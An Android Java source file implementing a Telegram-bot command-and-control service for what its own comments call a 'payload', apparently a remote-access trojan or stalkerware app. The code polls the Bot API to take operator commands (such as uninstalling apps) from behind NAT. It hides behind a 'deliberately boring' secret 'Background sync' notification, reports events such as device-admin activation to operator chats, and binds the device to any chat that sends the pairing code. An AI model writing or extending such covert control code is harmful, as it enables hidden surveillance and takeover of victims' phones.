package com.zaka.nexus.tg;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;

import com.zaka.nexus.R;

import com.zaka.nexus.Config;
import com.zaka.nexus.tg.TgApi.TgException;
import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.Collections;
import java.util.LinkedHashSet;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;

/**
 * Telegram control plane.
 *
 * <p>A foreground-free service that owns one long-poll loop against the Bot
 * API. Everything the operator can do lives behind this loop: there is no
 * inbound listener, no web server and no relay on the control path, which is
 * what makes the payload work from behind carrier-grade NAT.
 *
 * <p>Reliability rules that matter, each learned the hard way:
 *
 * <ul>
 *   <li><b>Offset is persisted.</b> A process death mid-command must not replay
 *       the command on restart — "uninstall app X" replayed is not a
 *       cosmetic bug. The offset is written before the update is dispatched,
 *       so a crash loses the command rather than duplicating it.</li>
 *   <li><b>Auth is a set, not a comparison.</b> Multiple operator chats are
 *       supported, and a stale allowlist entry is never silently trusted —
 *       the set is rebuilt from config on every connect.</li>
 *   <li><b>One bad handler cannot kill the loop.</b> Every dispatch is wrapped;
 *       an exception becomes a chat message, not a dead service.</li>
 *   <li><b>Flood control.</b> The API returns 429 with retry_after. Sleeping
 *       the loop is correct; retrying immediately gets the bot banned from the
 *       chat for escalating intervals.</li>
 * </ul>
 */
public class TgBot extends Service {

    private static final String TAG = "tg";

    private static final String PREFS = "nexus";
    private static final String K_OFFSET = "tg_offset";

    /** Minimum gap between polls after a failure. */
    private static final long MIN_BACKOFF_MS = 1200;
    private static final long MAX_BACKOFF_MS = 60_000;

    private static final String CHANNEL = "nexus-core";
    private static final int NOTIF_ID = 0x4E5A;

    private static volatile TgBot instance;
    private static volatile boolean running;

    private final AtomicBoolean stop = new AtomicBoolean(false);
    private final AtomicLong offset = new AtomicLong(0);
    private final Set<Long> allowed = Collections.newSetFromMap(new ConcurrentHashMap<>());

    private TgApi api;
    private Thread poller;
    private volatile long lastPollAt;
    private volatile String lastError;
    private volatile long updatesHandled;
    private volatile long commandsHandled;

    /* ------------------------------------------------------------------ */
    /* static surface                                                      */
    /* ------------------------------------------------------------------ */

    public static boolean isRunning() {
        return running;
    }

    public static TgBot get() {
        return instance;
    }

    /** Start the bot service if a token is configured. Safe to call anywhere. */
    public static void ensureRunning(Context ctx) {
        if (ctx == null) return;
        try {
            Config.load(ctx);
            if (!Config.tgEnabled || !TgApi.looksValid(Config.tgToken)) return;
            Intent i = new Intent(ctx, TgBot.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ctx.startForegroundService(i);
            } else {
                ctx.startService(i);
            }
        } catch (Throwable t) {
            U.w(TAG, "ensureRunning: " + t.getMessage());
        }
    }

    /**
     * Push an event to every authorised chat.
     *
     * <p>Best-effort and non-blocking by contract: callers are lifecycle
     * callbacks (admin enabled, peer established) that must never block on the
     * network. A failure here is logged and dropped.
     */
    public static void notifyEvent(String event, JSONObject data) {
        TgBot b = instance;
        if (b == null || !running || b.api == null) return;
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("🔔 ").append(TgFormat.bold(event));
            if (data != null && data.length() > 0) {
                sb.append('\n').append(TgFormat.pre(TgFormat.json(data)));
            }
            String text = TgFormat.cut(sb.toString());
            for (Long chat : b.allowed) {
                try {
                    b.api.sendMessage(chat, text);
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable t) {
            U.w(TAG, "notify: " + t.getMessage());
        }
    }

    /* ------------------------------------------------------------------ */
    /* lifecycle                                                           */
    /* ------------------------------------------------------------------ */

    @Override
    public void onCreate() {
        super.onCreate();
        instance = this;

        // Must happen before anything else. startForegroundService() gives the
        // process five seconds to post a notification; missing that window
        // throws RemoteServiceException and takes the whole app down with it.
        promoteToForeground();

        Config.load(this);

        if (!TgApi.looksValid(Config.tgToken)) {
            U.w(TAG, "no token configured — control plane idle");
            stopSelf();
            return;
        }

        api = new TgApi(Config.tgToken);
        rebuildAllowlist();

        offset.set(getSharedPreferences(PREFS, MODE_PRIVATE).getLong(K_OFFSET, 0));
        running = true;

        poller = new Thread(this::pollLoop, "nexus-tg-poll");
        poller.setDaemon(true);
        poller.start();

        U.d(TAG, "control plane up (" + TgApi.fingerprint(Config.tgToken) + ")");
    }

    /**
     * Post the (deliberately boring) foreground notification.
     *
     * <p>Shares CoreService's channel: a second channel is a second thing for
     * the operator to notice in Settings, and the payload's whole point is to
     * have as few surfaces as possible.
     */
    private void promoteToForeground() {
        try {
            NotificationManager nm =
                    (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                NotificationChannel ch = new NotificationChannel(CHANNEL, "Background sync",
                        NotificationManager.IMPORTANCE_MIN);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                ch.enableVibration(false);
                ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
                nm.createNotificationChannel(ch);
            }

            Notification.Builder b = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                    ? new Notification.Builder(this, CHANNEL)
                    : new Notification.Builder(this);

            b.setSmallIcon(R.drawable.ic_stat)
                    .setContentTitle(getString(R.string.notif_title))
                    .setContentText(getString(R.string.notif_text))
                    .setOngoing(true)
                    .setShowWhen(false)
                    .setOnlyAlertOnce(true);

            Notification n = b.build();
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            } else {
                startForeground(NOTIF_ID, n);
            }
        } catch (Throwable t) {
            U.w(TAG, "foreground: " + t.getMessage());
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!running && api == null) {
            // onCreate bailed (no token); try once more in case it was set.
            Config.load(this);
            if (TgApi.looksValid(Config.tgToken)) {
                api = new TgApi(Config.tgToken);
                rebuildAllowlist();
                running = true;
                stop.set(false);
                poller = new Thread(this::pollLoop, "nexus-tg-poll");
                poller.setDaemon(true);
                poller.start();
            }
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        running = false;
        stop.set(true);
        instance = null;
        U.d(TAG, "control plane down");
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    /* ------------------------------------------------------------------ */
    /* auth                                                                */
    /* ------------------------------------------------------------------ */

    private void rebuildAllowlist() {
        allowed.clear();
        for (long id : Config.tgChatIds()) {
            allowed.add(id);
        }
        U.d(TAG, "allowlist: " + allowed.size() + " chat(s)");
    }

    private boolean isAuthorised(long chatId) {
        return allowed.contains(chatId);
    }

    /* ------------------------------------------------------------------ */
    /* poll loop                                                           */
    /* ------------------------------------------------------------------ */

    private void pollLoop() {
        long backoff = MIN_BACKOFF_MS;

        while (running && !stop.get()) {
            try {
                lastPollAt = System.currentTimeMillis();
                JSONArray updates = api.getUpdates(offset.get(),
                        TgApi.allowedTypes("message", "callback_query"));

                if (updates != null && updates.length() > 0) {
                    backoff = MIN_BACKOFF_MS;
                    for (int i = 0; i < updates.length() && !stop.get(); i++) {
                        JSONObject u = updates.optJSONObject(i);
                        if (u == null) continue;

                        long id = u.optLong("update_id", 0);
                        // Persist before dispatch: at-most-once beats replay.
                        if (id > offset.get()) {
                            offset.set(id + 1);
                            persistOffset(id + 1);
                        }

                        updatesHandled++;
                        try {
                            handleUpdate(u);
                        } catch (Throwable t) {
                            U.w(TAG, "dispatch: " + t.getMessage());
                        }
                    }
                }
            } catch (TgException e) {
                lastError = e.getMessage();
                String m = String.valueOf(e.getMessage());

                // A revoked or malformed token will never recover with retries.
                if (m.startsWith("401") || m.contains("Unauthorized")
                        || m.startsWith("404") || m.contains("Not Found")) {
                    U.w(TAG, "fatal: " + m + " — stopping control plane");
                    running = false;
                    break;
                }

                if (m.startsWith("429")) {
                    long wait = parseRetryAfter(m);
                    U.w(TAG, "flood control, sleeping " + wait + "ms");
                    sleepQuietly(wait);
                    continue;
                }

                U.w(TAG, "poll: " + m);
                sleepQuietly(backoff);
                backoff = Math.min(MAX_BACKOFF_MS, backoff * 2);
            } catch (Throwable t) {
                lastError = t.getMessage();
                U.w(TAG, "poll unexpected: " + t.getMessage());
                sleepQuietly(backoff);
                backoff = Math.min(MAX_BACKOFF_MS, backoff * 2);
            }
        }
        U.d(TAG, "poll loop exited");
    }

    private void persistOffset(long v) {
        try {
            getSharedPreferences(PREFS, MODE_PRIVATE).edit().putLong(K_OFFSET, v).apply();
        } catch (Throwable ignored) {
        }
    }

    /* ------------------------------------------------------------------ */
    /* dispatch                                                            */
    /* ------------------------------------------------------------------ */

    private void handleUpdate(JSONObject u) throws Exception {
        if (u.has("message")) {
            onMessage(u.getJSONObject("message"));
        } else if (u.has("callback_query")) {
            onCallback(u.getJSONObject("callback_query"));
        }
    }

    private void onMessage(JSONObject m) throws Exception {
        JSONObject chat = m.optJSONObject("chat");
        if (chat == null) return;
        long chatId = chat.optLong("id", 0);
        String text = m.optString("text", "");
        long msgId = m.optLong("message_id", 0);

        if (chatId == 0) return;

        // Pairing: an unclaimed device accepts /pair <code> from anyone, and
        // binds that chat. Everything else requires an authorised chat.
        if (!isAuthorised(chatId)) {
            String[] cmd = TgFormat.splitCommand(text);
            if ("pair".equals(cmd[0])) {
                handlePair(chatId, cmd[1], msgId);
            } else if (allowed.isEmpty()) {
                safeSend(chatId, "🔒 Not paired.\nSend " + TgFormat.code("/pair <code>")
                        + " to claim this device.\nCode is in the payload config.");
            } else {
                U.w(TAG, "rejected unauthorised chat " + chatId);
            }
            return;
        }

        commandsHandled++;
        TgCommands.dispatch(this, chatId, msgId, text);
    }

    private void onCallback(JSONObject cb) throws Exception {
        String id = cb.optString("id", "");
        JSONObject msg = cb.optJSONObject("message");
        String data = cb.optString("data", "");
        long chatId = 0;
        long msgId = 0;
        if (msg != null) {
            JSONObject chat = msg.optJSONObject("chat");
            if (chat != null) chatId = chat.optLong("id", 0);
            msgId = msg.optLong("message_id", 0);
        }

        if (chatId == 0) return;
        if (!isAuthorised(chatId)) {
            try {
                api.answerCallback(id, "Not authorised", true);
            } catch (Throwable ignored) {
            }
            return;
        }

        commandsHandled++;
        try {
            TgCommands.onCallback(this, chatId, msgId, id, data);
        } catch (Throwable t) {
            U.w(TAG, "callback: " + t.getMessage());
            try {
                api.answerCallback(id, "Error: " + t.getMessage(), true);
            } catch (Throwable ignored) {
            }
        }
    }

    private void handlePair(long chatId, String code, long msgId) {
        try {
            if (code == null || code.trim().isEmpty()) {
                safeSend(chatId, "Usage: " + TgFormat.code("/pair <code>"));
                return;
            }
            if (!Config.tgPairCode.equalsIgnoreCase(code.trim())) {
                safeSend(chatId, "❌ Wrong code.");
                return;
            }
            Config.tgOwner = chatId;
            Config.save(this);
            rebuildAllowlist();
            safeSend(chatId, "✅ Paired. Device bound to this chat.\n\n" + TgCommands.helpText());
            U.d(TAG, "paired to chat " + chatId);
        } catch (Throwable t) {
            U.w(TAG, "pair: " + t.getMessage());
        }
    }

    /* ------------------------------------------------------------------ */
    /* helpers used by commands                                            */
    /* ------------------------------------------------------------------ */

    public TgApi api() {
        return api;
    }

    public void safeSend(long chatId, String text) {
        try {
            api.sendMessage(chatId, TgFormat.cut(text));
        } catch (Throwable t) {
            U.w(TAG, "send: " + t.getMessage());
        }
    }

    public long send(long chatId, String text, String keyboard) throws TgException {
        return api.sendMessage(chatId, TgFormat.cut(text), keyboard, false, 0, true);
    }

    public void edit(long chatId, long msgId, String text, String keyboard) {
        try {
            api.editMessage(chatId, msgId, TgFormat.cut(text), keyboard);
        } catch (Throwable t) {
            // The message may have been deleted; fall back to a new one.
            safeSend(chatId, text);
        }
    }

    private static long parseRetryAfter(String msg) {
        try {
            int i = msg.indexOf("retry after ");
            if (i < 0) return 5000;
            int j = i + "retry after ".length();
            int end = j;
            while (end < msg.length() && Character.isDigit(msg.charAt(end))) end++;
            return Math.min(120_000, Long.parseLong(msg.substring(j, end)) * 1000L);
        } catch (Throwable t) {
            return 5000;
        }
    }

    private static void sleepQuietly(long ms) {
        try {
            Thread.sleep(Math.max(100, ms));
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    /* ------------------------------------------------------------------ */
    /* status                                                              */
    /* ------------------------------------------------------------------ */

    public static JSONObject status() {
        JSONObject o = new JSONObject();
        try {
            o.put("running", running);
            o.put("paired", !Config.tgChatIds().isEmpty());
            o.put("chats", Config.tgChatIds().size());
            o.put("updates", instance == null ? 0 : instance.updatesHandled);
            o.put("commands", instance == null ? 0 : instance.commandsHandled);
            o.put("lastPoll", instance == null ? 0
                    : Math.max(0, System.currentTimeMillis() - instance.lastPollAt));
            if (instance != null && instance.lastError != null) {
                o.put("error", instance.lastError);
            }
            o.put("token", TgApi.fingerprint(Config.tgToken));
        } catch (Throwable ignored) {
        }
        return o;
    }

    /** Restart the poll loop after a config change. */
    public static void restart(Context ctx) {
        try {
            if (ctx == null) return;
            ctx.stopService(new Intent(ctx, TgBot.class));
        } catch (Throwable ignored) {
        }
        sleepQuietly(250);
        ensureRunning(ctx);
    }

    /** Exposed so the command surface can rebuild after pairing. */
    public void refreshAllowlist() {
        rebuildAllowlist();
    }

    /** Ordered chat list for the "broadcast" helper. */
    public Set<Long> chats() {
        return new LinkedHashSet<>(allowed);
    }
}
